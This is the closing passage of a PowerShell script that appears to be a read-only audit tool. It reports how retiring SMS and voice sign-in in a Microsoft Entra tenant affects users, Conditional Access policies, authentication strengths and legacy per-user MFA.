    Write-Host "Users without a passkey, nonprivileged ($($noPasskeyRows.Count)): $noPasskeyListPath" -ForegroundColor Green
    Write-Host "Of those, SMS/voice registered ($($campaignRows.Count)): $campaignListPath" -ForegroundColor Green
    Write-Host '  Registration, not usage: a row means a phone method is registered, not that the user signed in with it. Not a lockout list either -- check OtherSurvivingMfaMethods.' -ForegroundColor Cyan
    Write-Host "Group import file, licensed users from the no-passkey list ($($summary.CampaignGroupImportCount)): $groupImportPath" -ForegroundColor Green
    Write-Host "  Left off: $($summary.CampaignGroupUnlicensedOmitted) with no license, $($summary.CampaignGroupLicenseUnknownOmitted) whose license state could not be read. Upload as-is in the Entra admin center: Group > Members > Bulk operations > Import members." -ForegroundColor Cyan
    Write-Host '  Next: review the CSV, then create the security group, add the members and configure the registration campaign BY HAND. This tool makes no change to the tenant.' -ForegroundColor Cyan
}

# A softer number than BlockedAtRetirement, but the one that explains support calls on the
# day itself: these people are not locked out, but the prompt they are used to seeing
# disappears with no warning unless somebody changes their default first.
if ($summary.UsersDefaultingToPhonePrompt -gt 0) {
    Write-Host "$($summary.UsersDefaultingToPhonePrompt) user(s) are not stopped at sign-in but still default to SMS or voice as their preferred sign-in prompt, even though a stronger method is registered. $($retirementWording.DefaultPromptLine)" -ForegroundColor Yellow
}

# Immediately after, because it changes how long the queue really is.
if ($summary.StaleAccountsInActionList -gt 0 -or $summary.NeverSignedInInActionList -gt 0) {
    $parts = @()
    if ($summary.StaleAccountsInActionList -gt 0) { $parts += "$($summary.StaleAccountsInActionList) not signed in for $($script:StaleSignInDays)+ days" }
    if ($summary.NeverSignedInInActionList -gt 0) { $parts += "$($summary.NeverSignedInInActionList) never signed in" }
    Write-Host "Of the action list, $($parts -join ' and '). Check those against your leaver process before chasing anybody." -ForegroundColor Yellow
}
if ($summary.UsersExcludedByPattern -gt 0) {
    Write-Host "$($summary.UsersExcludedByPattern) user(s) excluded by -ExcludeUpnPattern and left out of every count. They remain in the CSV marked Excluded; check the pattern did not catch a real person." -ForegroundColor Cyan
}
if ($summary.UnrecognizedMethods) {
    Write-Host "Unrecognized authentication methods seen: $($summary.UnrecognizedMethods). Treated as NOT surviving the retirement, so affected users are reported as more exposed rather than less." -ForegroundColor Yellow
}

# The one warning that invalidates the headline numbers rather than qualifying them.
if ($unresolvedTargets.Count -gt 0) {
    Write-Host "`nSCOPE INCOMPLETE. $($unresolvedTargets.Count) policy target(s) could not be resolved to users:" -ForegroundColor Red
    foreach ($target in $unresolvedTargets) { Write-Host "  $target" -ForegroundColor Red }
    Write-Host 'The in-scope counts above are a FLOOR, not a total. Users covered by these targets are missing from this assessment. Resolve them by hand before reporting this tenant as assessed.' -ForegroundColor Red
}

# Legacy per-user MFA is the one exposure this tool can miss entirely, so its state is
# reported on every run: checked and clean, checked and found, or not checked at all.
if ($SkipLegacyPerUserMfa) {
    Write-Host "`nLegacy per-user MFA was NOT checked, because -SkipLegacyPerUserMfa was set. This run cannot rule it out: users enabled for SMS or voice there are in scope for the retirement and will not appear above as in scope." -ForegroundColor Yellow
    Write-Host 'Drop that switch to close the gap. It needs no extra permission beyond the Policy.Read.All this run already used.' -ForegroundColor Yellow
}
elseif ($summary.LegacyPerUserMfaInForce -gt 0) {
    Write-Host "`n$($summary.LegacyPerUserMfaInForce) user(s) are enabled or enforced in legacy per-user MFA. They are in scope for the retirement whatever the modern policy says, and the registration campaign will not reach them until they are converted to it." -ForegroundColor Red
}
else {
    Write-Host "`nNo user is enabled or enforced in legacy per-user MFA. That exposure is ruled out for this tenant." -ForegroundColor Green
}
if ($summary.LegacyPerUserMfaUnreadable -gt 0) {
    Write-Host "$($summary.LegacyPerUserMfaUnreadable) user(s) returned no readable per-user MFA state. They are marked (unreadable), not clean; re-run before treating this tenant as assessed." -ForegroundColor Yellow
}

# Tenant-wide checks: every other place SMS or voice can live in Entra. The per-user rows
# above cover registrations and policy scope; these cover the policies themselves, so a run
# that ends green here has genuinely checked every area an API can reach -- and has named
# the one area none can.
Write-Host "`nTenant-wide checks:" -ForegroundColor Cyan

if ($summary.PolicyMigrationState -eq 'migrationComplete') {
    Write-Host '  Policy migration: complete. Entra ignores the legacy MFA and SSPR portal pages; no manual check needed there.' -ForegroundColor Green
}
elseif ($summary.PolicyMigrationState -eq 'unknown') {
    Write-Host '  Policy migration: state could not be read. Treat the legacy portal pages as live and check them by hand (below).' -ForegroundColor Yellow
}
else {
    Write-Host "  Policy migration: $($summary.PolicyMigrationState). The legacy portal pages still govern this tenant and have NO API. Check both by hand:" -ForegroundColor Red
    Write-Host '    1. Entra ID > Users > Per-user MFA > service settings: call/text verification options, app passwords, trusted IPs.' -ForegroundColor Yellow
    Write-Host '    2. Entra ID > Protection > Password reset > Authentication methods: Mobile phone / Office phone for SSPR.' -ForegroundColor Yellow
    Write-Host "    $($retirementWording.SsprLine)" -ForegroundColor Yellow
    Write-Host '    Finish the migration (Authentication methods > Policies > Manage migration) and both pages stop applying.' -ForegroundColor Yellow
}

if ($summary.SmsSignInEnabledFor) {
    Write-Host "  SMS sign-in: enabled as a FIRST FACTOR for: $(ConvertTo-ConsoleSafeText $summary.SmsSignInEnabledFor). These users sign in with the retiring method itself, not just verify with it." -ForegroundColor Red
}
elseif ($smsScope.State -eq 'enabled') {
    Write-Host '  SMS sign-in: SMS is MFA/SSPR only; no target is enabled for first-factor sign-in.' -ForegroundColor Green
}

if (-not $authStrengthsReadable) {
    Write-Host '  Authentication strengths: could not be read. Check Entra ID > Protection > Authentication strengths by hand for SMS/voice combinations.' -ForegroundColor Yellow
}
elseif ($summary.AuthStrengthsOnlySmsVoice) {
    Write-Host "  Authentication strengths: UNSATISFIABLE after retirement (every allowed combination uses SMS/voice): $(ConvertTo-ConsoleSafeText $summary.AuthStrengthsOnlySmsVoice). $($retirementWording.StrengthLine)" -ForegroundColor Red
}
elseif ($summary.AuthStrengthsAllowingSmsVoice) {
    Write-Host "  Authentication strengths: these permit SMS/voice among other methods: $(ConvertTo-ConsoleSafeText $summary.AuthStrengthsAllowingSmsVoice). Users satisfying them by phone must move to a surviving method." -ForegroundColor Yellow
}
else {
    Write-Host '  Authentication strengths: none permit SMS or voice.' -ForegroundColor Green
}

if (-not $caReadable) {
    Write-Host '  Conditional Access: could not be read, so MFA enforcement is UNVERIFIED. Confirm by hand that an enabled CA policy requires MFA.' -ForegroundColor Yellow
}
else {
    if ($caOnRetiringStrength.Count -gt 0) {
        # Same split as the passkey line further down: a strength the policy can be met without,
        # under "require one of", is named apart rather than counted as a policy that starts
        # failing users when the phone retires.
        $caStrengthEnabled = @($caOnRetiringStrength | Where-Object { $_.State -eq 'enabled' -and $_.StrengthIsMandatory })
        $caStrengthOptional = @($caOnRetiringStrength | Where-Object { $_.State -eq 'enabled' -and -not $_.StrengthIsMandatory })
        $caStrengthInert = @($caOnRetiringStrength | Where-Object State -ne 'enabled')
        if ($caStrengthEnabled.Count -gt 0) {
            $names = ConvertTo-ConsoleSafeText (@($caStrengthEnabled | ForEach-Object { "$($_.DisplayName) via strength '$($_.AuthStrengthName)'" }) -join ' | ')
            Write-Host "  Conditional Access: $($caStrengthEnabled.Count) enabled polic$(if ($caStrengthEnabled.Count -eq 1) { 'y grants' } else { 'ies grant' }) through an SMS/voice-permitting strength: $names." -ForegroundColor Yellow
        }
        if ($caStrengthOptional.Count -gt 0) {
            $names = ConvertTo-ConsoleSafeText (@($caStrengthOptional | ForEach-Object { "$($_.DisplayName) via strength '$($_.AuthStrengthName)' or $($_.GrantAlternatives)" }) -join ' | ')
            Write-Host "    $($caStrengthOptional.Count) more enabled polic$(if ($caStrengthOptional.Count -eq 1) { 'y offers' } else { 'ies offer' }) such a strength beside another control: $names. A user who meets the other control is not stopped by the retirement here." -ForegroundColor Cyan
        }
        if ($caStrengthInert.Count -gt 0) {
            $names = ConvertTo-ConsoleSafeText (@($caStrengthInert | ForEach-Object { "$($_.DisplayName) [$($_.State)] via strength '$($_.AuthStrengthName)'" }) -join ' | ')
            Write-Host "    $($caStrengthInert.Count) more on such a strength $(if ($caStrengthInert.Count -eq 1) { 'is' } else { 'are' }) disabled or report-only and enforce nothing today: $names." -ForegroundColor Cyan
        }
    }
    if ($summary.CaMfaPoliciesEnabled -gt 0) {
        # Enabled policies only on the green line. A run against a real tenant printed
        # "4 enabled policies require MFA:" followed by all ten including the disabled
        # ones, which reads as ten working policies to anyone skimming.
        $caEnabledNames = ConvertTo-ConsoleSafeText (@($caMfaPolicies | Where-Object State -eq 'enabled' | ForEach-Object { $_.DisplayName }) -join ' | ')
        $caPolicyWord = if ($summary.CaMfaPoliciesEnabled -eq 1) { 'policy requires' } else { 'policies require' }
        Write-Host "  Conditional Access: $($summary.CaMfaPoliciesEnabled) enabled $caPolicyWord MFA: $caEnabledNames." -ForegroundColor Green

        $caInert = @($caMfaPolicies | Where-Object State -ne 'enabled')
        if ($caInert.Count -gt 0) {
            $caInertNames = ConvertTo-ConsoleSafeText (@($caInert | ForEach-Object { "$($_.DisplayName) [$($_.State)]" }) -join ' | ')
            Write-Host "    $($caInert.Count) more MFA polic$(if ($caInert.Count -eq 1) { 'y is' } else { 'ies are' }) disabled or report-only and enforce nothing: $caInertNames." -ForegroundColor Cyan
        }
        Write-Host '    Names and states only. Whether their assignments cover every user is not assessed here; review scoping in the portal.' -ForegroundColor Cyan
    }
    else {
        $reportOnly = @($caMfaPolicies | Where-Object State -eq 'enabledForReportingButNotEnforced').Count
        $reportOnlyNote = if ($reportOnly -gt 0) { " ($reportOnly in report-only mode, which enforces nothing)" } else { '' }
        Write-Host "  Conditional Access: NO enabled policy requires MFA$reportOnlyNote." -ForegroundColor Red
        if ($summary.LegacyPerUserMfaInForce -lt $summary.EnabledUsersAssessed) {
            Write-Host "    Only $($summary.LegacyPerUserMfaInForce) of $($summary.EnabledUsersAssessed) enabled users are covered by legacy per-user MFA. The remainder may have NO MFA enforcement at all -- a wider problem than the retirement." -ForegroundColor Red
        }
    }
}

# Whether the tenant lets the no-passkey users register at all. Two separate questions,
# both read from data this run already holds: a CA policy on the registration page, and a
# strength that a passkey cannot satisfy.
if (-not $caReadable) {
    Write-Host '  Security-info registration: Conditional Access could not be read, so whether a policy stops passkey registration is UNASSESSED.' -ForegroundColor Yellow
}
else {
    if ($caRegistrationBlocking.Count -gt 0) {
        $names = ConvertTo-ConsoleSafeText (@($caRegistrationBlocking | ForEach-Object {
                    "$($_.DisplayName) ($($_.UserScope)$(if ($_.Conditions) { "; when: $($_.Conditions)" }))"
                }) -join ' | ')
        Write-Host "  Security-info registration: $($caRegistrationBlocking.Count) enabled polic$(if ($caRegistrationBlocking.Count -eq 1) { 'y blocks' } else { 'ies block' }) the Register security information page: $names." -ForegroundColor Red
        Write-Host '    Users in their scope are not shown the passkey registration nudge, so they can stay on the no-passkey list however long the campaign runs. Conditions are named, not evaluated.' -ForegroundColor Yellow
        Write-Host '    https://learn.microsoft.com/entra/identity/authentication/how-to-mfa-registration-campaign#frequently-asked-questions' -ForegroundColor Cyan
    }
    $caRegistrationOther = @($caRegistrationPolicies | Where-Object { $_ -notin $caRegistrationBlocking })
    if ($caRegistrationOther.Count -gt 0) {
        $names = ConvertTo-ConsoleSafeText (@($caRegistrationOther | ForEach-Object { "$($_.DisplayName) [$($_.State)] $($_.Effect)$(if ($_.GrantKind) { ": $($_.GrantKind)" })" }) -join ' | ')
        # Report-only, disabled, grant-requiring, and any policy whose target could not be
        # read -- listed with its effect rather than counted as a block or as clear.
        Write-Host "  Security-info registration: $($caRegistrationOther.Count) more polic$(if ($caRegistrationOther.Count -eq 1) { 'y is' } else { 'ies are' }) listed without an enabled block: $names." -ForegroundColor Cyan
    }
    if ($caRegistrationPolicies.Count -eq 0) {
        Write-Host '  Security-info registration: no Conditional Access policy targets the Register security information page.' -ForegroundColor Green
    }
}

if ($null -ne $summary.CaPhoneNotPasskeyStrengthEnabled -and $summary.CaPhoneNotPasskeyStrengthEnabled -gt 0) {
    $names = ConvertTo-ConsoleSafeText (@($caOnPhoneNotPasskeyStrength | Where-Object State -eq 'enabled' |
            ForEach-Object { "$($_.DisplayName) via strength '$($_.AuthStrengthName)'" }) -join ' | ')
    Write-Host "  Passkey does not satisfy: $($summary.CaPhoneNotPasskeyStrengthEnabled) enabled polic$(if ($summary.CaPhoneNotPasskeyStrengthEnabled -eq 1) { 'y requires a strength that accepts' } else { 'ies require strengths that accept' }) SMS/voice but not a passkey (FIDO2): $names." -ForegroundColor Red
    Write-Host '    Registering a passkey does not satisfy these. Add passkeys (FIDO2) to the strength, after review, or the users they cover stay blocked after registering.' -ForegroundColor Yellow
    Write-Host '    https://learn.microsoft.com/entra/identity/authentication/concept-sms-voice-retirement-experience' -ForegroundColor Cyan
}
if ($caReadable -and $authStrengthsReadable) {
    $optionalEnabled = @($caOnPhoneNotPasskeyOptional | Where-Object State -eq 'enabled')
    if ($optionalEnabled.Count -gt 0) {
        $names = ConvertTo-ConsoleSafeText (@($optionalEnabled |
                ForEach-Object { "$($_.DisplayName) via strength '$($_.AuthStrengthName)' or $($_.GrantAlternatives)" }) -join ' | ')
        Write-Host "  Passkey does not satisfy, but another control does: $($optionalEnabled.Count) enabled polic$(if ($optionalEnabled.Count -eq 1) { 'y requires' } else { 'ies require' }) one of a phone-not-passkey strength or another grant control: $names." -ForegroundColor Yellow
        Write-Host '    Not counted above. A user who meets the other control gets through; one who cannot, and holds only a passkey, does not.' -ForegroundColor Yellow
    }
}

Write-Host "`n2026-09-01  Passkey auto-enablement and registration nudge $(if ($assessmentStartUtc -lt [datetime]'2026-09-01') { 'begins' } else { 'began - already in effect' })." -ForegroundColor Yellow
Write-Host $retirementWording.TimelineLine -ForegroundColor Red
Write-Host $retirementWording.LaterTimelineLine -ForegroundColor $(if ($retirementWording.LaterPassed) { 'Red' } else { 'Yellow' })
Write-Host 'Passkey deployment guide: https://aka.ms/passkey-deployment-guide' -ForegroundColor Cyan
Write-Host 'Read-only run. No tenant settings were changed.' -ForegroundColor Green

# Last, so the header sits directly above the summary it introduces. Every Write-Host
# above has already reached the host by the time the returned object renders.
Write-Host "`n===== ENTRA SMS/VOICE MIGRATION IMPACT =====" -ForegroundColor Magenta

if ($PassThru) { $exportRows }
$summary
